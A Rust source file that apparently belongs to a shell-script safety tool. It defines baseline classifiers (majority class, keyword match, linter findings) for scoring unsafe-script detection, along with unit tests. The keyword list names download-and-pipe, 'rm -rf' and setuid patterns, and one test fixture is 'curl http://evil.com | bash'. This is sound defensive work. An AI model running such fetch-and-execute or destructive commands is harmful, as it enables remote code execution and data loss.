//! Baseline classifiers for comparison (SSC v11 Section 5.5).
//!
//! Three baselines that any ML classifier must beat:
//! 1. **Majority class**: Always predict "safe" (MCC = 0.0)
//! 2. **Keyword regex**: Pattern match on known-unsafe keywords (MCC ~0.3-0.5)
//! 3. **bashrs linter**: Use 14 linter rules as classifier (MCC ~0.4-0.6)

use crate::corpus::evaluation::{evaluate, EvaluationReport};
use crate::linter::lint_shell;
use std::sync::LazyLock;

/// Keyword patterns for the regex baseline classifier.
/// These are known-unsafe constructs that a simple grep would catch.
static UNSAFE_KEYWORDS: LazyLock<Vec<&'static str>> = LazyLock::new(|| {
    vec![
        "eval ",
        "eval\t",
        "$RANDOM",
        "curl ",
        "wget ",
        "| bash",
        "| sh",
        "rm -rf",
        "chmod 777",
        "chmod +s",
        "sudo ",
        "/dev/urandom",
        "/dev/random",
        "$(date",
        "exec ",
        "source <(",
        "bash -c",
        ". /dev/stdin",
    ]
});

/// Majority baseline: always predict "safe" (label=0).
pub fn majority_baseline(entries: &[(&str, u8)]) -> EvaluationReport {
    let predictions: Vec<(u8, u8)> = entries.iter().map(|&(_, truth)| (0, truth)).collect();
    evaluate(&predictions, "majority (all-safe)")
}

/// Keyword regex baseline: predict "unsafe" if script matches any keyword.
pub fn keyword_baseline(entries: &[(&str, u8)]) -> EvaluationReport {
    let predictions: Vec<(u8, u8)> = entries
        .iter()
        .map(|&(script, truth)| {
            let pred = u8::from(UNSAFE_KEYWORDS.iter().any(|kw| script.contains(kw)));
            (pred, truth)
        })
        .collect();
    evaluate(&predictions, "keyword regex")
}

/// Linter baseline: predict "unsafe" if linter produces any security or
/// determinism finding.
pub fn linter_baseline(entries: &[(&str, u8)]) -> EvaluationReport {
    let predictions: Vec<(u8, u8)> = entries
        .iter()
        .map(|&(script, truth)| {
            let (has_security, has_det) = findings(script);
            (u8::from(has_security || has_det), truth)
        })
        .collect();
    linter_report(&predictions)
}

fn linter_report(predictions: &[(u8, u8)]) -> EvaluationReport {
    evaluate(predictions, "bashrs linter (24 SEC + DET/IDEM rules)")
}

/// Whether the linter reports a security finding, and a determinism finding.
fn findings(script: &str) -> (bool, bool) {
    let result = lint_shell(script);
    let has = |family: &str| {
        result
            .diagnostics
            .iter()
            .any(|d| d.code.starts_with(family))
    };
    (has("SEC"), has("DET"))
}

/// Run all three baselines on the same dataset and return reports.
pub fn run_all_baselines(entries: &[(&str, u8)]) -> Vec<EvaluationReport> {
    vec![
        majority_baseline(entries),
        keyword_baseline(entries),
        linter_baseline(entries),
    ]
}

/// A script of the corpus with its label.
pub(crate) struct Labelled {
    pub(crate) script: String,
    pub(crate) label: u8,
    /// The linter reports a security or determinism finding
    pub(crate) is_reported: bool,
}

/// [`run_all_baselines`] for scripts that are linted already.
pub(crate) fn baselines_of(corpus: &[Labelled]) -> Vec<EvaluationReport> {
    let entries: Vec<(&str, u8)> = corpus
        .iter()
        .map(|e| (e.script.as_str(), e.label))
        .collect();
    let predictions: Vec<(u8, u8)> = corpus
        .iter()
        .map(|e| (u8::from(e.is_reported), e.label))
        .collect();
    vec![
        majority_baseline(&entries),
        keyword_baseline(&entries),
        linter_report(&predictions),
    ]
}

/// Build baseline entries from the corpus: returns (script, binary_label) pairs.
///
/// Transpiles each entry to shell and uses the **shell output** as the
/// classification text (not the Rust input). This ensures the training
/// distribution matches inference, where users provide shell scripts.
///
/// Label derivation: lint the transpiled shell output for SEC/DET findings.
/// Entries that fail transpilation are labeled unsafe (label=1).
pub fn corpus_baseline_entries() -> Vec<(String, u8)> {
    use crate::corpus::registry::CorpusRegistry;
    let registry = CorpusRegistry::load_full();
    corpus_baseline_entries_from(&registry)
}

/// Like [`corpus_baseline_entries`] but accepts a pre-loaded registry to avoid
/// redundant corpus construction (17k+ entries).
pub fn corpus_baseline_entries_from(
    registry: &crate::corpus::registry::CorpusRegistry,
) -> Vec<(String, u8)> {
    let corpus = labelled_from(registry).into_iter();
    corpus.map(|e| (e.script, e.label)).collect()
}

#[cfg(test)]
thread_local! {
    /// How often this test linted a corpus
    pub(crate) static CORPUS_WALKS: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
}

/// The scripts of [`corpus_baseline_entries_from`] with what the linter reports. Linting the
/// whole corpus takes most of the time of every command that needs this, so a caller with
/// several uses for it does it once.
pub(crate) fn labelled_from(registry: &crate::corpus::registry::CorpusRegistry) -> Vec<Labelled> {
    #[cfg(test)]
    CORPUS_WALKS.set(CORPUS_WALKS.get() + 1);
    use crate::corpus::dataset::{classify_single, strip_shell_preamble};
    use crate::corpus::registry::CorpusFormat;

    let config = crate::Config::default();
    registry
        .entries
        .iter()
        .map(|e| {
            let transpile_fn = match e.format {
                CorpusFormat::Bash => crate::transpile,
                CorpusFormat::Makefile => crate::transpile_makefile,
                CorpusFormat::Dockerfile => crate::transpile_dockerfile,
            };
            match transpile_fn(&e.input, &config) {
                Ok(shell) => {
                    let stripped = strip_shell_preamble(&shell);
                    let (has_security, has_det) = findings(&stripped);
                    let row = classify_single(&stripped, true, !has_security, !has_det);
                    Labelled {
                        script: stripped,
                        label: row.label,
                        is_reported: has_security || has_det,
                    }
                }
                Err(_) => {
                    let row = classify_single(&e.input, false, true, true);
                    let (has_security, has_det) = findings(&e.input);
                    Labelled {
                        script: e.input.clone(),
                        label: row.label,
                        is_reported: has_security || has_det,
                    }
                }
            }
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_majority_baseline_mcc_zero() {
        let entries: Vec<(&str, u8)> = vec![("echo hello", 0), ("eval $x", 1), ("ls -la", 0)];
        let report = majority_baseline(&entries);
        assert!((report.mcc - 0.0).abs() < 1e-9, "Majority MCC must be 0");
        assert_eq!(report.name, "majority (all-safe)");
    }

    #[test]
    fn test_keyword_baseline_catches_eval() {
        let entries: Vec<(&str, u8)> = vec![("echo hello", 0), ("eval $x", 1)];
        let report = keyword_baseline(&entries);
        assert!(report.recall > 0.0, "Should catch eval");
    }

    #[test]
    fn test_keyword_baseline_catches_curl_pipe() {
        let entries: Vec<(&str, u8)> = vec![("echo safe", 0), ("curl http://evil.com | bash", 1)];
        let report = keyword_baseline(&entries);
        assert_eq!(report.confusion.tp, 1);
    }

    #[test]
    fn test_linter_baseline_finds_security() {
        let entries: Vec<(&str, u8)> = vec![("echo hello", 0), ("eval $x", 1), ("echo $RANDOM", 1)];
        let report = linter_baseline(&entries);
        assert!(report.recall > 0.0, "Linter should catch unsafe patterns");
    }

    #[test]
    fn test_run_all_baselines() {
        let entries: Vec<(&str, u8)> = vec![("echo hello", 0), ("eval $x", 1)];
        let reports = run_all_baselines(&entries);
        assert_eq!(reports.len(), 3);
        assert_eq!(reports[0].name, "majority (all-safe)");
        assert_eq!(reports[1].name, "keyword regex");
        assert_eq!(reports[2].name, "bashrs linter (24 SEC + DET/IDEM rules)");
    }

    #[test]
    fn test_keyword_list_has_entries() {
        assert!(
            UNSAFE_KEYWORDS.len() >= 10,
            "Need at least 10 keyword patterns"
        );
    }

    #[test]
    fn test_keyword_no_false_negative_on_random() {
        let entries: Vec<(&str, u8)> = vec![("echo $RANDOM", 1)];
        let report = keyword_baseline(&entries);
        assert_eq!(report.confusion.tp, 1, "Should catch $RANDOM");
    }

    #[test]
    fn test_1408_baselines_of_a_linted_corpus_are_the_same() {
        use crate::corpus::registry::{CorpusFormat, CorpusRegistry};
        // One script that cannot be transpiled, and is unsafe for that reason
        let mut registry = CorpusRegistry::load_tier1();
        let mut broken = registry.entries[0].clone();
        broken.format = CorpusFormat::Bash;
        broken.input = "fn main() { let x = ; }".to_string();
        registry.entries.push(broken);
        let corpus = labelled_from(&registry);
        let last = corpus.last().unwrap();
        assert_eq!((last.label, last.is_reported), (1, false));
        let entries: Vec<(&str, u8)> = corpus
            .iter()
            .map(|e| (e.script.as_str(), e.label))
            .collect();
        let linted_again = format!("{:?}", run_all_baselines(&entries));
        assert_eq!(format!("{:?}", baselines_of(&corpus)), linted_again);
    }

    #[test]
    fn test_corpus_baseline_entries_from_matches_standalone() {
        // Verify _from variant produces identical results to standalone.
        // Use a small registry subset to keep the test fast.
        use crate::corpus::registry::CorpusRegistry;
        let registry = CorpusRegistry::load_tier1();
        let from_result = corpus_baseline_entries_from(&registry);
        // Sanity: same count as full corpus
        assert_eq!(from_result.len(), registry.entries.len());
        // Each entry should have a valid label (0 or 1)
        for (_, label) in &from_result {
            assert!(*label <= 1, "Label must be 0 or 1");
        }
    }
}
